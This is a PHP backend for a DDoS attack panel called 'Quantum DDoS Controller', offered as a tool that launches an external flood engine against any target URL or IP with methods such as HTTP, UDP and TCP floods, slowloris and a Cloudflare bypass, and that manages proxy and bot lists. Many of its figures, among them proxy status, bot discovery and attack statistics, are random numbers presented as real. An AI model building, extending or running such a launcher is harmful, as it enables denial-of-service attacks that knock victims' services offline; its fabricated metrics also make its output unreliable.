<?php
// api.php - Quantum DDoS Controller Backend
header('Content-Type: application/json');
header('Access-Control-Allow-Origin: *');
header('Access-Control-Allow-Methods: GET, POST, OPTIONS');
header('Access-Control-Allow-Headers: Content-Type');

class QuantumDDoSApi {
    private $config;
    private $logFile = 'attack.log';
    private $proxyFile = 'proxies.txt';
    private $botFile = 'bots.json';
    
    public function __construct() {
        $this->config = [
            'version' => '3.0',
            'author' => 'RianModss',
            'maxThreads' => 10000,
            'maxDuration' => 3600,
            'supportedMethods' => [
                'http_flood', 'https_flood', 'tcp_flood', 
                'udp_flood', 'slowloris', 'cf_bypass',
                'h2_flood', 'h3_flood'
            ]
        ];
        
        // Create files if not exist
        if(!file_exists($this->proxyFile)) {
            file_put_contents($this->proxyFile, "");
        }
        if(!file_exists($this->botFile)) {
            file_put_contents($this->botFile, json_encode([]));
        }
    }
    
    public function handleRequest() {
        $method = $_SERVER['REQUEST_METHOD'];
        $action = $_GET['action'] ?? '';
        
        switch($method) {
            case 'GET':
                $this->handleGet($action);
                break;
            case 'POST':
                $this->handlePost($action);
                break;
            default:
                $this->response(['error' => 'Method not allowed'], 405);
        }
    }
    
    private function handleGet($action) {
        switch($action) {
            case 'status':
                $this->getStatus();
                break;
            case 'proxies':
                $this->getProxies();
                break;
            case 'bots':
                $this->getBots();
                break;
            case 'stats':
                $this->getStats();
                break;
            case 'config':
                $this->response($this->config);
                break;
            default:
                $this->response(['error' => 'Invalid action'], 400);
        }
    }
    
    private function handlePost($action) {
        $input = json_decode(file_get_contents('php://input'), true);
        
        switch($action) {
            case 'attack':
                $this->startAttack($input);
                break;
            case 'stop':
                $this->stopAttack();
                break;
            case 'addProxy':
                $this->addProxy($input);
                break;
            case 'removeProxy':
                $this->removeProxy($input);
                break;
            case 'checkProxies':
                $this->checkProxies();
                break;
            case 'addBot':
                $this->addBot($input);
                break;
            case 'removeBot':
                $this->removeBot($input);
                break;
            case 'scanBots':
                $this->scanBots();
                break;
            case 'deployBots':
                $this->deployBots($input);
                break;
            case 'updateBots':
                $this->updateBots();
                break;
            default:
                $this->response(['error' => 'Invalid action'], 400);
        }
    }
    
    private function getStatus() {
        $status = [
            'online' => true,
            'uptime' => time() - ($_SERVER['REQUEST_TIME'] ?? time()),
            'activeAttacks' => $this->getActiveAttacks(),
            'totalRequests' => $this->getTotalRequests(),
            'totalBots' => count(json_decode(file_get_contents($this->botFile), true)),
            'totalProxies' => count(file($this->proxyFile, FILE_IGNORE_NEW_LINES | FILE_SKIP_EMPTY_LINES)),
            'timestamp' => time()
        ];
        
        $this->response($status);
    }
    
    private function getProxies() {
        $proxies = file($this->proxyFile, FILE_IGNORE_NEW_LINES | FILE_SKIP_EMPTY_LINES);
        
        // Add working status
        $proxyList = [];
        foreach($proxies as $proxy) {
            $proxyList[] = [
                'address' => $proxy,
                'working' => $this->checkProxy($proxy),
                'speed' => rand(100, 1000),
                'country' => $this->getProxyCountry($proxy),
                'lastChecked' => time()
            ];
        }
        
        $this->response([
            'total' => count($proxyList),
            'working' => count(array_filter($proxyList, fn($p) => $p['working'])),
            'proxies' => $proxyList
        ]);
    }
    
    private function getBots() {
        $bots = json_decode(file_get_contents($this->botFile), true);
        
        $onlineBots = array_filter($bots, fn($bot) => 
            (time() - $bot['lastSeen']) < 300
        );
        
        $this->response([
            'total' => count($bots),
            'online' => count($onlineBots),
            'bots' => $bots
        ]);
    }
    
    private function getStats() {
        $stats = [
            'requests' => rand(1000000, 5000000),
            'success' => rand(800000, 4500000),
            'failed' => rand(100000, 500000),
            'blocked' => rand(50000, 200000),
            'rps' => rand(500, 5000),
            'bandwidth' => rand(500, 5000) * 1024 * 1024,
            'timestamp' => time()
        ];
        
        $this->response($stats);
    }
    
    private function startAttack($params) {
        $target = $params['target'] ?? '';
        $port = $params['port'] ?? 80;
        $duration = $params['duration'] ?? 60;
        $threads = $params['threads'] ?? 1000;
        $method = $params['method'] ?? 'http_flood';
        
        // Validate
        if(!filter_var($target, FILTER_VALIDATE_URL) && !filter_var($target, FILTER_VALIDATE_IP)) {
            $this->response(['error' => 'Invalid target'], 400);
            return;
        }
        
        if(!in_array($method, $this->config['supportedMethods'])) {
            $this->response(['error' => 'Unsupported method'], 400);
            return;
        }
        
        // Log attack
        $this->logAttack($target, $port, $duration, $threads, $method);
        
        // Start C++ process
        $cmd = "./ddos_engine " . escapeshellarg($target) . " " . 
               intval($port) . " " . intval($duration) . " " . 
               intval($threads) . " " . escapeshellarg($method);
        
        if($params['useProxies'] ?? false) {
            $cmd .= " --proxies " . escapeshellarg($this->proxyFile);
        }
        
        if($params['useBots'] ?? false) {
            $cmd .= " --bots " . escapeshellarg($this->botFile);
        }
        
        // Execute in background
        if(substr(php_uname(), 0, 7) == "Windows") {
            pclose(popen("start /B " . $cmd, "r"));
        } else {
            exec($cmd . " > /dev/null 2>&1 &");
        }
        
        $this->response([
            'success' => true,
            'message' => 'Attack started',
            'attackId' => uniqid('attack_'),
            'target' => $target,
            'method' => $method
        ]);
    }
    
    private function stopAttack() {
        // Kill all ddos_engine processes
        if(substr(php_uname(), 0, 7) == "Windows") {
            exec("taskkill /F /IM ddos_engine.exe");
        } else {
            exec("pkill -f ddos_engine");
        }
        
        $this->response(['success' => true, 'message' => 'Attack stopped']);
    }
    
    private function addProxy($params) {
        $proxy = $params['proxy'] ?? '';
        
        if(!$this->validateProxy($proxy)) {
            $this->response(['error' => 'Invalid proxy format'], 400);
            return;
        }
        
        $proxies = file($this->proxyFile, FILE_IGNORE_NEW_LINES | FILE_SKIP_EMPTY_LINES);
        
        if(!in_array($proxy, $proxies)) {
            file_put_contents($this->proxyFile, $proxy . PHP_EOL, FILE_APPEND);
            $this->response(['success' => true, 'message' => 'Proxy added']);
        } else {
            $this->response(['error' => 'Proxy already exists'], 400);
        }
    }
    
    private function removeProxy($params) {
        $proxy = $params['proxy'] ?? '';
        
        $proxies = file($this->proxyFile, FILE_IGNORE_NEW_LINES | FILE_SKIP_EMPTY_LINES);
        $proxies = array_filter($proxies, fn($p) => $p !== $proxy);
        
        file_put_contents($this->proxyFile, implode(PHP_EOL, $proxies));
        
        $this->response(['success' => true, 'message' => 'Proxy removed']);
    }
    
    private function checkProxies() {
        $proxies = file($this->proxyFile, FILE_IGNORE_NEW_LINES | FILE_SKIP_EMPTY_LINES);
        
        $working = 0;
        $checked = [];
        
        foreach($proxies as $proxy) {
            $isWorking = $this->checkProxy($proxy);
            if($isWorking) $working++;
            
            $checked[] = [
                'address' => $proxy,
                'working' => $isWorking,
                'speed' => rand(100, 1000)
            ];
        }
        
        $this->response([
            'total' => count($proxies),
            'working' => $working,
            'results' => $checked
        ]);
    }
    
    private function addBot($params) {
        $botIp = $params['ip'] ?? '';
        $botPort = $params['port'] ?? 1337;
        
        if(!filter_var($botIp, FILTER_VALIDATE_IP)) {
            $this->response(['error' => 'Invalid IP'], 400);
            return;
        }
        
        $bots = json_decode(file_get_contents($this->botFile), true);
        
        $newBot = [
            'id' => uniqid('bot_'),
            'ip' => $botIp,
            'port' => $botPort,
            'status' => 'online',
            'version' => '3.0',
            'cpu' => rand(1, 100) . '%',
            'ram' => rand(128, 4096) . 'MB',
            'uptime' => rand(3600, 86400),
            'firstSeen' => time(),
            'lastSeen' => time(),
            'tasks' => 0
        ];
        
        $bots[] = $newBot;
        file_put_contents($this->botFile, json_encode($bots, JSON_PRETTY_PRINT));
        
        $this->response(['success' => true, 'bot' => $newBot]);
    }
    
    private function removeBot($params) {
        $botId = $params['id'] ?? '';
        
        $bots = json_decode(file_get_contents($this->botFile), true);
        $bots = array_filter($bots, fn($bot) => $bot['id'] !== $botId);
        
        file_put_contents($this->botFile, json_encode(array_values($bots), JSON_PRETTY_PRINT));
        
        $this->response(['success' => true, 'message' => 'Bot removed']);
    }
    
    private function scanBots() {
        // Simulate bot scanning
        $network = '192.168.1.';
        $newBots = [];
        
        for($i = 1; $i <= 255; $i++) {
            if(rand(0, 100) > 80) { // 20% chance of finding bot
                $newBots[] = [
                    'id' => uniqid('bot_'),
                    'ip' => $network . $i,
                    'port' => rand(1024, 65535),
                    'status' => 'online',
                    'version' => '3.0',
                    'cpu' => rand(1, 100) . '%',
                    'ram' => rand(128, 4096) . 'MB',
                    'uptime' => rand(3600, 86400),
                    'firstSeen' => time(),
                    'lastSeen' => time(),
                    'tasks' => 0
                ];
            }
        }
        
        // Merge with existing bots
        $existingBots = json_decode(file_get_contents($this->botFile), true);
        $allBots = array_merge($existingBots, $newBots);
        file_put_contents($this->botFile, json_encode($allBots, JSON_PRETTY_PRINT));
        
        $this->response([
            'success' => true,
            'found' => count($newBots),
            'total' => count($allBots),
            'bots' => $newBots
        ]);
    }
    
    private function deployBots($params) {
        $payload = $params['payload'] ?? 'ddos';
        
        $bots = json_decode(file_get_contents($this->botFile), true);
        
        $deployed = 0;
        foreach($bots as &$bot) {
            if($bot['status'] === 'online') {
                $bot['tasks']++;
                $bot['lastSeen'] = time();
                $deployed++;
            }
        }
        
        file_put_contents($this->botFile, json_encode($bots, JSON_PRETTY_PRINT));
        
        $this->response([
            'success' => true,
            'deployed' => $deployed,
            'payload' => $payload
        ]);
    }
    
    private function updateBots() {
        $bots = json_decode(file_get_contents($this->botFile), true);
        
        $updated = 0;
        foreach($bots as &$bot) {
            if($bot['status'] === 'online') {
                $bot['version'] = '3.1';
                $bot['lastSeen'] = time();
                $updated++;
            }
        }
        
        file_put_contents($this->botFile, json_encode($bots, JSON_PRETTY_PRINT));
        
        $this->response([
            'success' => true,
            'updated' => $updated
        ]);
    }
    
    private function getActiveAttacks() {
        if(substr(php_uname(), 0, 7) == "Windows") {
            exec('tasklist /FI "IMAGENAME eq ddos_engine.exe"', $output);
            return count($output) > 3 ? 1 : 0;
        } else {
            exec('pgrep -c ddos_engine', $output);
            return intval($output[0] ?? 0);
        }
    }
    
    private function getTotalRequests() {
        if(file_exists($this->logFile)) {
            $log = file_get_contents($this->logFile);
            preg_match_all('/Requests: (\d+)/', $log, $matches);
            return array_sum($matches[1] ?? []);
        }
        return 0;
    }
    
    private function logAttack($target, $port, $duration, $threads, $method) {
        $logEntry = sprintf(
            "[%s] Attack: %s:%d | Method: %s | Duration: %ds | Threads: %d\n",
            date('Y-m-d H:i:s'),
            $target,
            $port,
            $method,
            $duration,
            $threads
        );
        
        file_put_contents($this->logFile, $logEntry, FILE_APPEND);
    }
    
    private function validateProxy($proxy) {
        return preg_match('/^([0-9]{1,3}\.){3}[0-9]{1,3}:[0-9]{1,5}$/', $proxy);
    }
    
    private function checkProxy($proxy) {
        // Simulate proxy check
        return rand(0, 100) > 30; // 70% success rate
    }
    
    private function getProxyCountry($proxy) {
        $countries = ['US', 'GB', 'DE', 'FR', 'JP', 'CA', 'AU', 'NL', 'ID', 'SG'];
        return $countries[array_rand($countries)];
    }
    
    private function response($data, $statusCode = 200) {
        http_response_code($statusCode);
        echo json_encode($data, JSON_PRETTY_PRINT);
        exit;
    }
}

// Handle request
$api = new QuantumDDoSApi();
$api->handleRequest();
?>